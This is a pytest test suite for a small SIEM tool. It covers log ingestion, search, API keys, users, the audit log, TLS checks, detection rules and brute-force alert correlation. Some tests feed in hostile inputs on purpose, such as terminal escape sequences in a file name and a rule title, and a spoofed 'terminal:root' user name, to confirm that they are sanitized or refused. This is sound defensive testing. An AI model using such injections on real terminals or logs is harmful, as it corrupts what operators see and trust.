import json
import os
import re
import shutil
import signal
import socket
import sqlite3
import subprocess
import sys
import time
import urllib.error
import urllib.request
from contextlib import contextmanager
from datetime import UTC, datetime, timedelta
from pathlib import Path
from types import SimpleNamespace

import pytest
from browsing import Browser, use_fast_hashes
from samples import attack, demo

from minisiem import audit, cli, users
from minisiem.cli import main
from minisiem.health import Health
from minisiem.sources import load_sources
from minisiem.storage import Pruned


@pytest.fixture
def db(tmp_path):
    return str(tmp_path / "siem.sqlite3")


@pytest.fixture
def log(tmp_path):
    path = tmp_path / "events.jsonl"
    path.write_text("".join(line + "\n" for line in demo()))
    return str(path)


@pytest.fixture
def full(db, log, capsys):
    """A database with the demo events. The last line of the demo is no event."""
    assert main(["add", log, "--db", db]) == 1
    capsys.readouterr()
    return db


def test_the_demo(db, log, capsys):
    assert main(["add", log, "--db", db]) == 1
    out, err = capsys.readouterr()
    assert out == ""
    assert "8 events stored" in err
    assert "line 9: unknown field 'source.adress'" in err
    assert "lines that are NOT stored: 1" in err

    # One attacker with two forms of his address.
    assert main(["search", "failed", "--where", "source.ip=198.51.100.7", "--db", db]) == 0
    events = [json.loads(line) for line in capsys.readouterr().out.splitlines()]
    assert [event["user.name"] for event in events] == ["deploy", "deploy", "root", "admin"]


def test_a_file_without_a_mistake(db, tmp_path, capsys):
    good = tmp_path / "good.jsonl"
    good.write_text(demo()[0])
    assert main(["add", str(good), "--db", db]) == 0
    assert capsys.readouterr().err == f"minisiem: {str(good)!r}: 1 events stored\n"


def test_add_the_log_of_the_honeypot(db, capsys):
    log = str(Path(__file__).parent / "honeypot.jsonl")
    assert main(["add", log, "--format", "honeytrap", "--db", db]) == 0
    assert capsys.readouterr().err == f"minisiem: {log!r}: 24 events stored\n"
    # As normal events, it is wrong, and nothing is stored.
    assert main(["add", log, "--db", db]) == 1
    assert "0 events stored" in capsys.readouterr().err


def test_add_a_report_that_is_none(db, tmp_path, capsys):
    path = tmp_path / "report.json"
    path.write_text('{"alert": "beacon"}\n')
    assert main(["add", str(path), "--format", "netsentry", "--db", db]) == 1
    err = capsys.readouterr().err
    assert "0 events stored" in err and "netsentry detect --format json" in err
    with pytest.raises(SystemExit):
        main(["add", str(path), "--format", "syslog", "--db", db])


@pytest.mark.parametrize(
    ("arguments", "found"),
    [
        ([], 8),
        (["accepted password"], 1),
        (["accept*"], 1),
        (["--where", "host.name=web01.example.com"], 6),
        (["--where", "event.category=authentication", "--where", "event.outcome=success"], 1),
        (["--where", "user.name=a=b"], 0),
        (["--since", "2026-12-30T08:15:00Z", "--until", "2026-12-30T13:15:04+05:00"], 1),
        (["example", "--limit", "1"], 1),
        (["absent"], 0),
        (["--", "--where"], 0),
    ],
)
def test_search(full, capsys, arguments, found):
    assert main(["search", "--db", full, *arguments]) == 0
    out, err = capsys.readouterr()
    assert len(out.splitlines()) == found
    assert ("no such event" in err) == (found == 0)
    assert ("there are more" in err) == ("--limit" in arguments)


def test_the_output_is_harmless_for_a_terminal(full, capsys):
    main(["search", "root", "--db", full])
    out = capsys.readouterr().out
    assert "\\u001b[2J" in out
    assert out.isascii() and "\x1b" not in out


@pytest.mark.parametrize(
    ("arguments", "why"),
    [
        (["search", "--where", "user.name"], "must be FIELD=VALUE"),
        (["search", "--where", "source.adress=1"], "unknown field"),
        (["search", "--where", "source.ip=x"], "not an IP address"),
        (["search", "..."], "no letter and no number"),
        (["search", "--since", "yesterday"], "not a time with a zone"),
        (["search", "--since", "2026-12-30"], "not a time with a zone"),
        (["search", "--limit", "0"], "whole number"),
        (["search", "--limit", "1_0"], "whole number"),
        (["prune"], "--days"),
        (["prune", "--days", "0"], "whole number"),
        (["prune", "--days", "-1"], "whole number"),
        (["prune", "--days", "1e1"], "whole number"),
        (["prune", "--day", "1"], "--day"),
        (["add"], "FILE"),
        (["add", "x", "--max-mb", "0"], "whole number"),
        (["collect"], "--config"),
        (["collect", "--config", "missing.toml"], "No such file"),
        (["health", "x"], "x"),
        (["key"], "action"),
        (["key", "add"], "NAME"),
        (["key", "add", "Web 01"], "only small letters"),
        (["key", "add", "web01\n"], "only small letters"),
        (["key", "revoke", "web01"], "no key 'web01'"),
        (["serve", "--listen", "web01:8514"], "an IP address and a port"),
        (["serve", "--listen", "65536"], "an IP address and a port"),
        (["serve", "--listen", "-1"], "--listen"),
        (["serve", "--listen", "\u0661"], "an IP address and a port"),
        (["serve", "--listen", "192.0.2.1:8514"], "everybody on the way could read the keys"),
        (["serve", "--listen", "0.0.0.0:0"], "everybody on the way could read the keys"),
        (["serve", "--listen", "[::]:0"], "everybody on the way could read the keys"),
        (["serve", "--tls-cert", "x"], "only possible together"),
        (["serve", "--listen", "192.0.2.1:8514", "--tls-key", "x"], "only possible together"),
        (["serve", "--tls-cert", "x", "--tls-key", "x"], "cannot use the certificate: No such"),
        (["serve", "--tls-cert", __file__, "--tls-key", __file__], "cannot use the certificate"),
        (["serve", "--per-minute", "0"], "whole number"),
        (["dashboard", "--name", "siem.example.com:443"], "without a port"),
        (["dashboard", "--name", "http://siem.example.com"], "only a name"),
        (["dashboard", "--name", ""], "only a name"),
        (["dashboard", "--tls-key", "x"], "only possible together"),
        (["dashboard", "--tls-cert", "x", "--tls-key", "x"], "cannot use the certificate: No such"),
        (["user"], "action"),
        (["user", "add", "ijlal"], "--role"),  # no default, or everybody would get too much
        (["user", "add", "ijlal", "--role", "root"], "invalid choice: 'root'"),
        (["user", "add", "terminal:root", "--role", "admin"], "only small letters"),
        (["user", "role", "ijlal", "Admin"], "invalid choice: 'Admin'"),
        (["audit", "--limit", "0"], "whole number"),
        (["alert"], "action"),
        (["alert", "update"], "RULE"),
        (["alert", "list", "--limit", "0"], "whole number"),
        (["alert", "show"], "ALERT"),
        (["alert", "show", "0"], "whole number"),
        (["alert", "show", str(2**63)], "whole number"),
        (["alert", "set", "1", "clsoed"], "invalid choice: 'clsoed'"),
        ([], "command"),
    ],
)
def test_wrong_usage(full, capsys, arguments, why):
    try:
        code = main([*arguments, "--db", full] if arguments else [])
    except SystemExit as stop:
        code = stop.code
    out, err = capsys.readouterr()
    assert (code, out) == (2, "")
    assert why in err


@pytest.mark.parametrize(
    "command",
    [
        ["search"],
        ["prune", "--days", "1"],
        ["health"],
        ["key", "list"],
        ["key", "revoke", "a"],
        ["user", "list"],
        ["user", "reset", "a"],
        ["audit"],
        ["alert", "update", "x"],
        ["alert", "list"],
    ],
)
def test_other_commands_do_not_create_a_database(db, capsys, command):
    assert main([*command, "--db", db]) == 3
    assert "cannot use the database" in capsys.readouterr().err
    assert not os.path.exists(db)


def test_a_file_that_cannot_be_read(db, log, tmp_path, capsys):
    assert main(["add", str(tmp_path), "--db", db]) == 3
    assert main(["add", str(tmp_path / "missing\x1b"), log, "--db", db]) == 3
    err = capsys.readouterr().err
    assert "Is a directory" in err and "No such file" in err
    assert "\x1b" not in err
    main(["search", "--db", db])
    assert "no such event" in capsys.readouterr().err


def test_a_database_that_cannot_be_created(log, tmp_path, capsys):
    assert main(["add", log, "--db", str(tmp_path / "missing" / "x")]) == 3
    assert "cannot use the database" in capsys.readouterr().err


@pytest.mark.parametrize("command", [["add", "x"], ["search"], ["prune", "--days", "1"]])
def test_the_database_must_be_named(capsys, command):
    with pytest.raises(SystemExit) as stop:
        main(command)
    assert stop.value.code == 2
    assert "--db" in capsys.readouterr().err


def test_a_file_that_is_no_database(log, capsys):
    before = Path(log).read_text()
    assert main(["add", log, "--db", log]) == 3
    assert "not a database" in capsys.readouterr().err
    assert Path(log).read_text() == before


def test_a_full_database(db, tmp_path, capsys):
    big = tmp_path / "big.jsonl"
    line = json.dumps({"@timestamp": "2026-12-30T08:00:00Z", "message": "x" * 1000})
    big.write_text((line + "\n") * 2000)
    assert main(["add", str(big), "--db", db, "--max-mb", "1"]) == 3
    assert "full" in capsys.readouterr().err
    main(["search", "--db", db])
    assert "no such event" in capsys.readouterr().err


def test_only_the_first_problems_are_shown(db, tmp_path, capsys):
    bad = tmp_path / "bad.jsonl"
    bad.write_text("bad\n" * 5000)
    assert main(["add", str(bad), "--db", db]) == 1
    err = capsys.readouterr().err
    assert "0 events stored" in err and "NOT stored: 5,000" in err
    assert len(err.splitlines()) == 12


def test_prune(full, capsys, monkeypatch):
    assert main(["prune", "--days", "30", "--db", full]) == 0
    assert "0 events deleted" in capsys.readouterr().err
    monkeypatch.setattr(cli, "now", lambda: datetime(2036, 1, 1, tzinfo=UTC))
    assert main(["prune", "--days", "30", "--db", full]) == 0
    assert "8 events deleted" in capsys.readouterr().err


def test_prune_says_if_a_copy_is_left(full, capsys, monkeypatch):
    monkeypatch.setattr(cli, "prune", lambda db, before: Pruned(5, gone=False))
    assert main(["prune", "--days", "30", "--db", full]) == 3
    assert "still in the -wal file" in capsys.readouterr().err


def test_health(full, capsys, monkeypatch):
    # Not "everything is fine", because nobody collects anything.
    assert main(["health", "--db", full]) == 1
    assert "no source has ever been collected" in capsys.readouterr().err

    at = "2026-12-30T12:00:00.000000Z"
    good = Health("udp 127.0.0.1:1", at, at, 10, stored=1234, last_event=at)
    monkeypatch.setattr(cli, "load_health", lambda db: {"good": good})
    monkeypatch.setattr(cli, "now", lambda: datetime(2026, 12, 30, 12, tzinfo=UTC))
    assert main(["health", "--db", full]) == 0
    out, err = capsys.readouterr()
    assert out.splitlines()[1].split() == [
        "good",
        "ok",
        "1,234",
        "0",
        "0",
        "2026-12-30",
        "12:00:00",
    ]
    assert err == ""

    bad = Health("file x", at, at, 10, problem="cannot read")
    monkeypatch.setattr(cli, "load_health", lambda db: {"bad": bad, "good": good})
    assert main(["health", "--db", full]) == 1
    line = capsys.readouterr().out.splitlines()[1]
    assert line.split() == ["bad", "failing", "0", "0", "-", "never", "cannot", "read"]


def test_the_example_settings():
    path = Path(__file__).parent.parent / "examples" / "sources.toml"
    assert [source.name for source in load_sources(path)] == ["server-log", "network", "programs"]


@pytest.fixture
def collecting(tmp_path, db):
    """The real program, with one file and one free port."""
    (tmp_path / "app.log").write_text("2026-12-30T08:14:01Z web01 app: hello\n")
    settings = tmp_path / "sources.toml"
    settings.write_text(
        f'[log]\nfile = "{tmp_path / "app.log"}"\nformat = "syslog"\n'
        '[net]\ntcp = 0\nformat = "json"\n'
    )
    command = [sys.executable, "-m", "minisiem", "collect", "--config", str(settings), "--db", db]
    program = subprocess.Popen(command, stderr=subprocess.PIPE, text=True)  # noqa: S603
    lines = [program.stderr.readline() for _ in range(2)]
    yield program, lines, settings
    if program.poll() is None:
        program.kill()
    program.communicate()


@pytest.mark.parametrize("number", [signal.SIGTERM, signal.SIGINT])
def test_collect(collecting, db, capsys, number):
    program, lines, settings = collecting
    assert lines[0].startswith("minisiem: [log] reading syslog from 'file ")
    assert lines[1].startswith("minisiem: [net] reading json from 'tcp 127.0.0.1:0' (port ")
    port = int(lines[1].split()[-1].rstrip(")"))
    with socket.create_connection(("127.0.0.1", port)) as client:
        client.sendall(b'{"@timestamp": "2026-12-30T08:00:00Z", "message": "hello"}\n')

    # A second one would store every line of the file again.
    assert main(["collect", "--config", str(settings), "--db", db]) == 3
    assert "another collector already writes" in capsys.readouterr().err

    end = time.monotonic() + 10
    found = []
    while len(found) < 2 and time.monotonic() < end:
        main(["search", "hello", "--db", db])
        found = capsys.readouterr().out.splitlines()
    assert {json.loads(each)["minisiem.source"] for each in found} == {"log", "net"}
    assert main(["health", "--db", db]) == 0

    program.send_signal(number)
    assert program.communicate(timeout=10)[1] == "minisiem: stopped\n"
    assert program.returncode == 0
    files = sorted(each.name for each in Path(db).parent.glob("siem*"))
    assert files == ["siem.sqlite3", "siem.sqlite3-collector"]
    assert {each.stat().st_mode & 0o777 for each in Path(db).parent.glob("siem*")} == {0o600}


def test_collect_with_a_port_that_is_in_use(tmp_path, db, capsys):
    settings = tmp_path / "sources.toml"
    with socket.create_server(("127.0.0.1", 0)) as server:
        port = server.getsockname()[1]
        settings.write_text(f'[a]\ntcp = {port}\nformat = "json"\n')
        assert main(["collect", "--config", str(settings), "--db", db]) == 3
    err = capsys.readouterr().err
    assert err.startswith(
        f"minisiem: [a] cannot listen on tcp 127.0.0.1:{port}: Address already in"
    )
    assert not os.path.exists(db)


def test_collect_into_the_file_of_somebody_else(tmp_path, log, capsys):
    settings = tmp_path / "sources.toml"
    settings.write_text('[a]\ntcp = 0\nformat = "json"\n')
    before = Path(log).read_text()
    assert main(["collect", "--config", str(settings), "--db", log]) == 3
    assert "not a database" in capsys.readouterr().err
    assert Path(log).read_text() == before
    # A folder that is not there.
    assert main(["collect", "--config", str(settings), "--db", str(tmp_path / "no" / "x")]) == 3
    assert "cannot use the database" in capsys.readouterr().err


def test_keys(db, capsys, monkeypatch):
    monkeypatch.setattr(cli, "now", lambda: datetime(2026, 12, 30, 12, tzinfo=UTC))
    assert main(["key", "add", "web01", "--db", db]) == 0
    key, message = capsys.readouterr()
    # The key goes to the file, and the message to the terminal.
    assert key.startswith("minisiem_") and len(key) == 74
    assert key.strip() not in message and "Nobody can see it a second time" in message
    assert Path(db).stat().st_mode & 0o777 == 0o600

    assert main(["key", "add", "web01", "--db", db]) == 2
    out, err = capsys.readouterr()
    assert out == "" and "already a key 'web01'" in err

    assert main(["key", "list", "--db", db]) == 0
    out = capsys.readouterr().out
    assert out.splitlines()[1].split() == ["web01", "0", "never", "2026-12-30", "12:00:00"]
    assert key.strip() not in out

    assert main(["key", "revoke", "web01", "--db", db]) == 0
    assert "does not work any more" in capsys.readouterr().err
    assert main(["key", "list", "--db", db]) == 0
    assert len(capsys.readouterr().out.splitlines()) == 1


@pytest.fixture
def serving(db):
    """The real program, on a free port."""
    command = [sys.executable, "-m", "minisiem", "serve", "--listen", "0", "--db", db]
    program = subprocess.Popen(command, stderr=subprocess.PIPE, text=True)  # noqa: S603
    lines = [program.stderr.readline() for _ in range(2)]
    yield program, lines
    if program.poll() is None:
        program.kill()
    program.communicate()


def send_event(address, key):
    body = b'{"@timestamp": "2026-12-30T08:00:00Z", "message": "hello"}'
    headers = {"Authorization": f"Bearer {key}", "Content-Type": "application/x-ndjson"}
    request = urllib.request.Request(address, body, headers)  # noqa: S310 - our own server
    try:
        with urllib.request.urlopen(request, timeout=10) as answer:  # noqa: S310
            return answer.status
    except urllib.error.HTTPError as error:
        return error.code


@pytest.mark.parametrize("number", [signal.SIGTERM, signal.SIGINT])
def test_serve(serving, db, capsys, number):
    program, lines = serving
    assert lines[0].startswith("minisiem: taking events at http://127.0.0.1:")
    assert "there is no key" in lines[1]
    address = lines[0].split()[-1]

    # Nobody has ever made a key for this database.
    assert send_event(address, "minisiem_" + "0" * 64) == 401
    # A new key works at once, and a revoked one stops at once.
    main(["key", "add", "web01", "--db", db])
    key = capsys.readouterr().out.strip()
    assert send_event(address, key) == 200
    main(["key", "revoke", "web01", "--db", db])
    assert send_event(address, key) == 401
    capsys.readouterr()
    main(["search", "hello", "--db", db])
    assert json.loads(capsys.readouterr().out)["minisiem.source"] == "api:web01"

    program.send_signal(number)
    rest = program.communicate(timeout=10)[1].splitlines()
    assert rest == [
        "minisiem: [no key] refused (401): a valid key is necessary (from 127.0.0.1)",
        "minisiem: stopped",
    ]
    assert program.returncode == 0
    files = sorted(each.name for each in Path(db).parent.glob("siem*"))
    assert files == ["siem.sqlite3"]  # it was closed, and not killed


def test_serve_when_there_is_a_key(db, capsys):
    main(["key", "add", "web01", "--db", db])
    command = [sys.executable, "-m", "minisiem", "serve", "--listen", "0", "--db", db]
    with subprocess.Popen(command, stderr=subprocess.PIPE, text=True) as program:  # noqa: S603
        first = program.stderr.readline()
        program.terminate()
        rest = program.communicate(timeout=10)[1]
    assert first.startswith("minisiem: taking events at http://127.0.0.1:")
    assert rest == "minisiem: stopped\n"


@pytest.mark.parametrize("option", ["--tls-cert", "--tls-key"])
def test_serve_with_half_of_a_certificate(db, capsys, option):
    # Not a server without TLS, when somebody clearly wanted it. The port cannot be used, so that
    # this test ends also if the check is gone.
    with socket.create_server(("127.0.0.1", 0)) as server:
        port = str(server.getsockname()[1])
        assert main(["serve", "--listen", port, option, "x", "--db", db]) == 2
    err = capsys.readouterr().err
    assert err == "minisiem: --tls-cert and --tls-key are only possible together\n"


def test_serve_on_a_port_that_is_in_use(db, capsys):
    with socket.create_server(("127.0.0.1", 0)) as server:
        port = server.getsockname()[1]
        assert main(["serve", "--listen", str(port), "--db", db]) == 3
    err = capsys.readouterr().err
    assert err.startswith(f"minisiem: cannot listen on 127.0.0.1, port {port}: Address already in")
    assert not os.path.exists(db)


def test_serve_with_the_file_of_somebody_else(log, capsys):
    before = Path(log).read_text()
    assert main(["serve", "--listen", "0", "--db", log]) == 3
    assert "not a database" in capsys.readouterr().err
    assert Path(log).read_text() == before


# --- people and the dashboard


def in_audit(db, capsys):
    capsys.readouterr()
    assert main(["audit", "--db", db]) == 0
    entries = [json.loads(line) for line in capsys.readouterr().out.splitlines()]
    assert all(entry["who"] == audit.terminal().who for entry in entries)
    return [f"{entry['action']} {entry['detail']}".strip() for entry in entries][::-1]


def test_users(db, capsys, monkeypatch):
    use_fast_hashes(monkeypatch)
    monkeypatch.setattr(cli, "now", lambda: datetime(2026, 12, 30, 12, tzinfo=UTC))

    def user(*arguments):
        code = main(["user", *arguments, "--db", db])
        return code, *capsys.readouterr()

    code, password, message = user("add", "ijlal", "--role", "analyst")
    assert code == 0 and len(password.strip()) == 24
    assert password.strip() not in message and "Nobody can see it a second time" in message
    assert Path(db).stat().st_mode & 0o777 == 0o600
    code, out, err = user("add", "ijlal", "--role", "admin")
    assert (code, out, err) == (2, "", "minisiem: there is already a user 'ijlal'\n")

    assert user("role", "ijlal", "viewer") == (0, "", "minisiem: 'ijlal' is now viewer\n")
    code, out, _ = user("list")
    line = out.splitlines()[1].split()
    assert (code, line) == (0, ["ijlal", "viewer", "never", "2026-12-30", "12:00:00"])
    code, other, _ = user("reset", "ijlal")
    assert code == 0 and len(other.strip()) == 24 and other != password
    code, out, err = user("remove", "ijlal")
    assert (code, out) == (0, "") and "cannot log in any more" in err
    for command in (["role", "ijlal", "admin"], ["reset", "ijlal"], ["remove", "ijlal"]):
        assert user(*command) == (2, "", "minisiem: there is no user 'ijlal'\n")
    assert in_audit(db, capsys) == [
        "user added ijlal as analyst",
        "role changed ijlal is now viewer",
        "password reset ijlal",
        "user removed ijlal",
    ]


@pytest.mark.parametrize("command", [["role", "a", "admin"], ["reset", "a"], ["remove", "a"]])
def test_a_database_without_any_user(full, capsys, command):
    # The tables are not there yet, and this must not look like a damaged database.
    assert main(["user", *command, "--db", full]) == 2
    assert capsys.readouterr() == ("", "minisiem: there is no user 'a'\n")


def test_nobody_is_in_the_list(full, capsys):
    assert main(["user", "list", "--db", full]) == 0
    assert len(capsys.readouterr().out.splitlines()) == 1


def test_the_roles_are_the_same_everywhere():
    assert cli.ROLES == users.ROLES


def test_the_audit_log(db, capsys):
    main(["key", "add", "web01", "--db", db])
    main(["key", "add", "web01", "--db", db])  # there is one already, so nothing happens
    main(["key", "revoke", "web01", "--db", db])
    main(["key", "revoke", "web01", "--db", db])
    main(["prune", "--days", "30", "--db", db])
    before = datetime.now(UTC) - timedelta(days=30)
    assert in_audit(db, capsys) == [
        "key added web01",
        "key revoked web01",
        f"prune everything before {before:%Y-%m-%d}",
    ]
    assert main(["audit", "--limit", "1", "--db", db]) == 0
    [line] = capsys.readouterr().out.splitlines()
    assert json.loads(line)["action"] == "prune"


def test_an_empty_audit_log(full, capsys):
    assert main(["audit", "--db", full]) == 0
    assert capsys.readouterr() == ("", "minisiem: the audit log is empty\n")


def test_prune_leaves_a_trace(attacked, capsys, monkeypatch):
    main(["alert", "set", "1", "acknowledged", "--db", attacked])
    monkeypatch.setattr(cli, "now", lambda: datetime(2036, 1, 1, tzinfo=UTC))
    main(["prune", "--days", "1", "--db", attacked])
    # Somebody has set the clock to a later year to delete everything. This entry is still there.
    assert in_audit(attacked, capsys) == ["prune everything before 2035-12-31"]


@contextmanager
def start_dashboard(db, *options):
    command = [sys.executable, "-m", "minisiem", "dashboard", "--listen", "0", "--db", db, *options]
    program = subprocess.Popen(command, stderr=subprocess.PIPE, text=True)  # noqa: S603
    try:
        yield program
    finally:
        program.kill()  # it is over already, if the test did not fail
        program.communicate()


@pytest.mark.parametrize("number", [signal.SIGTERM, signal.SIGINT])
def test_dashboard(attacked, capsys, number):
    with start_dashboard(attacked) as program:
        first, second = (program.stderr.readline() for _ in range(2))
        port = int(re.fullmatch(r"minisiem: open http://127.0.0.1:(\d+)/ in a browser\n", first)[1])
        assert "there is no user, so nobody can log in" in second

        # A new user can log in at once, with the slow hash.
        main(["user", "add", "ijlal", "--role", "analyst", "--db", attacked])
        password = capsys.readouterr().out.strip()
        browser = Browser(SimpleNamespace(port=port, passwords={"ijlal": password}))
        assert browser.log_in("ijlal", "wrong").status == 403
        assert browser.log_in("ijlal").status == 303
        assert "SSH login after many failed ones" in browser.get("/").page
        form = {"number": 3, "seen": 197, "state": "acknowledged", "why": "I look at it"}
        assert browser.post("/alert", form).status == 303
        # And a removed one is logged out at once.
        main(["user", "remove", "ijlal", "--db", attacked])
        assert browser.get("/").headers["location"] == "/login"

        capsys.readouterr()
        main(["alert", "show", "3", "--db", attacked])
        assert "acknowledged by ijlal: 'I look at it'" in capsys.readouterr().err
        program.send_signal(number)
        assert program.communicate(timeout=10)[1] == "minisiem: stopped\n"
        assert program.returncode == 0


def test_dashboard_when_there_is_a_user(attacked, monkeypatch):
    use_fast_hashes(monkeypatch)
    main(["user", "add", "ijlal", "--role", "viewer", "--db", attacked])
    with start_dashboard(attacked, "--name", "siem.example.com") as program:
        first = program.stderr.readline()
        program.terminate()
        assert re.search(r" open http://siem\.example\.com:\d+/ in a browser$", first)
        assert program.communicate(timeout=10)[1] == "minisiem: stopped\n"


@pytest.mark.parametrize("command", ["serve", "dashboard"])
@pytest.mark.parametrize("address", ["192.0.2.1:0", "[2001:db8::1]:0"])
def test_no_password_goes_over_the_network_without_encryption(full, capsys, command, address):
    assert main([command, "--listen", address, "--db", full]) == 2
    err = capsys.readouterr().err
    secret = {"serve": "the keys", "dashboard": "the passwords"}[command]
    assert f"everybody on the way could read {secret} and the events" in err


@pytest.mark.parametrize("address", ["0.0.0.0:0", "[::]:0"])
def test_dashboard_on_all_addresses_needs_a_name(full, capsys, address):
    assert main(["dashboard", "--listen", address, "--db", full]) == 2
    assert "Which name do people use? Say --name" in capsys.readouterr().err
    # With a name, the next check comes.
    assert main(["dashboard", "--listen", address, "--name", "a.example", "--db", full]) == 2
    assert "Use --tls-cert and --tls-key" in capsys.readouterr().err


def test_dashboard_does_not_create_a_database(db, capsys):
    # A wrong name would be an empty dashboard, and look like a quiet day.
    assert main(["dashboard", "--listen", "0", "--db", db]) == 3
    assert "cannot use the database" in capsys.readouterr().err
    assert not os.path.exists(db)


# --- rules

RULES = str(Path(__file__).parent.parent / "rules")
# Not a fixed number. A new rule needs two files in this folder, and no change here.
COUNT = len(list(Path(RULES).rglob("*.yml")))


@pytest.fixture
def bad_rule(tmp_path):
    path = tmp_path / "bad.yml"
    path.write_text("title: \x1b[2J")
    return str(path)


def test_check_rules(bad_rule, capsys):
    assert main(["check-rules", RULES]) == 0
    out, err = capsys.readouterr()
    assert out.splitlines()[0].split() == ["LEVEL", "ATT&CK", "ALERT", "RULE"]
    # A failed login alone is no alert, because it is a part of a correlation.
    assert "low            T1110                no     Failed SSH login" in out.splitlines()
    assert "high           T1110.001 T1078      yes    SSH login after many failed ones" in out
    assert err == f"minisiem: rules that can be used: {COUNT}\n"

    assert main(["check-rules", RULES, bad_rule]) == 1
    out, err = capsys.readouterr()
    assert len(out.splitlines()) == COUNT + 1
    assert err.splitlines() == [
        f"minisiem: {bad_rule!r}: not valid YAML",
        "minisiem: rules that are NOT used: 1",
        f"minisiem: rules that can be used: {COUNT}",
    ]


def test_our_rules_pass_their_tests(capsys):
    """This is the gate. check.sh runs it, and so does CI. A rule without test events stops here."""
    code = main(["test-rules", RULES])
    out, err = capsys.readouterr()
    assert code == 0, err
    assert out.splitlines()[0].split() == ["RESULT", "MATCH", "NO", "MATCH", "RULE"]
    # Every file in the folder is in the table, so none was skipped.
    assert [line.split()[0] for line in out.splitlines()[1:]] == ["ok"] * COUNT
    assert err.splitlines()[-1] == f"minisiem: rules that pass their tests: {COUNT}"


@pytest.fixture
def two_rules(tmp_path):
    """A folder with a copy of two rules, and their test events."""
    folder = tmp_path / "rules"
    folder.mkdir()
    for name in ("download_to_temp_folder", "ssh_failed_login"):
        for ending in (".yml", ".tests.jsonl"):
            shutil.copy(Path(RULES, name + ending), folder)
    return folder


def failed(capsys, folder):
    """What the program says about a folder with a mistake, without the names of the folders."""
    assert main(["test-rules", str(folder)]) == 1
    out, err = capsys.readouterr()
    return out, err.replace("minisiem: ", "").replace(f"{folder}/", "").splitlines()


def test_a_new_rule_without_tests(two_rules, capsys):
    (two_rules / "ssh_failed_login.tests.jsonl").unlink()
    out, err = failed(capsys, two_rules)
    assert "FAILED       0         0  Failed SSH login" in out.splitlines()
    assert err == [
        "rules that can be used: 2",
        "'ssh_failed_login.tests.jsonl': cannot read it: No such file or directory",
        "rules that do NOT pass their tests: 1",
        "rules that pass their tests: 1",
    ]


def test_somebody_breaks_a_rule(two_rules, capsys):
    path = two_rules / "ssh_failed_login.yml"
    path.write_text(path.read_text().replace("message|startswith", "message|contains"))
    assert main(["check-rules", str(path)]) == 0  # It is still a valid rule.
    capsys.readouterr()
    out, err = failed(capsys, two_rules)
    assert "FAILED       4         5  Failed SSH login" in out.splitlines()
    assert err[1].startswith("'ssh_failed_login.tests.jsonl': line 7: the rule finds this: ")


def test_somebody_deletes_a_rule(two_rules, capsys):
    (two_rules / "ssh_failed_login.yml").unlink()
    _, err = failed(capsys, two_rules)
    assert err == [
        "rules that can be used: 1",
        "'ssh_failed_login.tests.jsonl': there is no rule for these events",
        "rules that pass their tests: 1",
    ]


def test_a_rule_that_cannot_be_used_does_not_pass(two_rules, capsys):
    (two_rules / "ssh_failed_login.yml").write_text("title: a")
    _, err = failed(capsys, two_rules)
    # One problem, and not also "there is no rule for these events".
    assert err == [
        "'ssh_failed_login.yml': id is missing",
        "rules that are NOT used: 1",
        "rules that can be used: 1",
        "rules that pass their tests: 1",
    ]


@pytest.mark.parametrize("path", [".", "missing"])
def test_no_rules_at_all_is_not_a_pass(tmp_path, monkeypatch, capsys, path):
    monkeypatch.chdir(tmp_path)
    assert main(["test-rules", path]) == 1
    assert capsys.readouterr().err.endswith("minisiem: rules that pass their tests: 0\n")


def test_detect(full, capsys):
    assert main(["detect", RULES, "--db", full]) == 0
    out, err = capsys.readouterr()
    found = [json.loads(line) for line in out.splitlines()]
    assert [each["event_id"] for each in found] == [1, 2, 3, 4, 5, 6]
    assert found[5]["rule"] == {
        "id": "1bf947ab-8ef0-4c7a-943b-f08268dbc6aa",
        "title": "Download to a folder for temporary files",
        "level": "medium",
        "techniques": ["T1105"],
    }
    assert found[5]["event"]["user.name"] == "deploy"
    # It must say that a part of the rules does nothing here.
    count = sum("\ncorrelation:" in path.read_text() for path in Path(RULES).glob("*.yml"))
    unused = f"minisiem: correlations that are not used here, but only in 'alert update': {count}"
    assert err.splitlines()[-2:] == [unused, "minisiem: events checked: 8, matches: 6"]


def test_detect_with_a_bad_rule(full, bad_rule, capsys):
    # The good rules still work, but nobody can believe that everything is fine.
    assert main(["detect", bad_rule, RULES, "--db", full]) == 1
    out, err = capsys.readouterr()
    assert len(out.splitlines()) == 6
    assert "rules that are NOT used: 1" in err

    assert main(["detect", bad_rule, "--db", full]) == 1
    out, err = capsys.readouterr()
    assert out == "" and "rules that can be used: 0" in err and "events checked" not in err


def test_detect_goes_by_the_time_of_arrival(db, tmp_path, capsys, monkeypatch):
    line = '{"@timestamp": "%s", "event.module": "sshd", "event.outcome": "failure"}\n'
    for day, time_in_event in ((29, "2026-12-29T00:00:00Z"), (30, "1970-01-01T00:00:00Z")):
        monkeypatch.setattr(cli, "now", lambda day=day: datetime(2026, 12, day, 12, tzinfo=UTC))
        log = tmp_path / "log.jsonl"
        log.write_text(line % time_in_event)
        main(["add", str(log), "--db", db])
    capsys.readouterr()
    # The second event says that it is from 1970. With that time, nobody would ever see it.
    assert main(["detect", RULES, "--arrived-since", "2026-12-30T12:00:00Z", "--db", db]) == 0
    [found] = [json.loads(line) for line in capsys.readouterr().out.splitlines()]
    assert found["event"]["@timestamp"].startswith("1970")


def test_detect_without_a_database(db, capsys):
    assert main(["detect", RULES, "--db", db]) == 3
    assert not os.path.exists(db)


# --- alerts


@pytest.fixture
def attacked(db, tmp_path, capsys):
    """A database with an attack, and its alerts: 1 many attempts, 2 many users, 3 a login."""
    path = tmp_path / "attack.jsonl"
    path.write_text("".join(line + "\n" for line in attack()))
    assert main(["add", str(path), "--db", db]) == 0
    assert main(["alert", "update", RULES, "--db", db]) == 0
    capsys.readouterr()
    return db


def test_alert_update(db, tmp_path, capsys):
    path = tmp_path / "attack.jsonl"
    path.write_text("".join(line + "\n" for line in attack()))
    main(["add", str(path), "--db", db])
    capsys.readouterr()
    assert main(["alert", "update", RULES, "--db", db]) == 0
    out, err = capsys.readouterr()
    found = [json.loads(line) for line in out.splitlines()]
    assert [(each["level"], each["events"], each["state"]) for each in found] == [
        ("medium", 200, "open"),
        ("medium", 200, "open"),
        ("high", 197, "open"),
    ]
    assert {each["subject"]["source.ip"] for each in found} == {"203.0.113.50"}
    assert err.splitlines()[1:] == [
        "minisiem: events checked: 204, alerts with new events: 3",
        "minisiem: alerts that are new or open again: 3",
    ]
    # Nothing is new, so nobody gets a second message.
    assert main(["alert", "update", RULES, "--db", db]) == 0
    out, err = capsys.readouterr()
    assert out == "" and "events checked: 0, alerts with new events: 0" in err


